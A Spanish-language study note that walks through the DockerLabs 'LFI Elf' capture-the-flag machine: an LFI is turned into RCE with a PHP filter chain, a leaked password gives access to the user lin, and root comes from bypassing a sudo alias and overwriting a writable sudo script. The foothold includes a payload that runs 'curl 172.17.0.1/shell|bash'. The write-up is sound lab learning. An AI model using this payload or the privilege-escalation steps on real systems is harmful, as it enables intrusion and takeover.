---
tipo: fuente
autor: "DockerLabs"
url: "https://dockerlabs.es/"
formato: máquina
leido: 
aliases:
  - DockerLabs LFI Elf
  - LFI Elf
tags:
  - dominio/web
  - plataforma/linux
---

# @dockerlabs-lfi-elf

## De qué va

Máquina **LFI Elf** de DockerLabs (Linux, Media). Cadena **web → root**: un **LFI** se escala a RCE por **PHP filter chain**, y el root esquiva un **alias malicioso** que bloquea `sudo` para abusar de un script con sudo.

## Cadena en una línea

`gobuster` → `/secret.txt` (pista) → `index.php?search=` **LFI** (`/etc/passwd`) → **LFI2RCE** por **php filter chain** (synacktiv) → `www-data` → `passwords.txt` filtra `lin:agentelinsecreto` → `su lin` → `alias sudo=` malicioso bloquea `sudo -l` → uso `/usr/bin/sudo` (ruta absoluta) → `NOPASSWD: /tmp/script.sh` escribible → SUID bash → `root`.

## Foothold — LFI → PHP filter chain

> **Técnica:** [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]] · [[LFI a RCE - PHP filter chain]]
>
> 1. `gobuster` → `/secret.txt`. `wfuzz` sobre parámetros → `index.php?search=` es **LFI**; `?search=/etc/passwd` revela `lin`.
> 2. **php filter chain** (sin necesidad de subir archivo): el generador de synacktiv arma una cadena de `php://filter/...` que materializa un payload PHP arbitrario:
>    ```bash
>    python3 php_filter_chain_generator.py --chain '<?= `curl 172.17.0.1/shell|bash` ?>'
>    # pegar como ?search=<cadena>
>    ```
> 3. **Confirma:** reverse shell `www-data`; `passwords.txt` → `lin:agentelinsecreto` → `su lin`.

^foothold

## Root — alias malicioso + sudo script escribible

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Alias malicioso - ocultar sudo]]
>
> 1. `sudo -l` falla: hay `alias sudo='/usr/local/bin/sudo_wrapper.sh'`. Lo esquivo con la **ruta absoluta**: `/usr/bin/sudo -l` → `NOPASSWD: /tmp/script.sh`.
> 2. `/tmp/script.sh` es escribible: `echo 'chmod u+s /bin/bash' > /tmp/script.sh; sudo /tmp/script.sh`.
> 3. **Confirma:** `/bin/bash -p` → `root`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI a RCE - PHP filter chain]] · [[Sudo - abuso de binario permitido (GTFOBins)]] (`probado:` → fecha real **solo si lo corrí**, `contexto: dockerlabs-lfi-elf`)
- [ ] Candidato a zettel: **PHP filter chain** — LFI→RCE sin subir archivo, encadenando `php://filter`. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **alias que oculta `sudo`** (usar ruta absoluta `/usr/bin/sudo`).

## Notas

La joya es el **PHP filter chain**: convierte un LFI en RCE sin necesidad de upload ni `phar://` ni log poisoning — encadena filtros de conversión de `php://filter` hasta generar bytes PHP arbitrarios. El privesc tiene una vuelta de OPSEC inversa: un **alias malicioso** en el `.bashrc` del user intercepta `sudo` para ocultar la config real; la ruta absoluta lo evita.
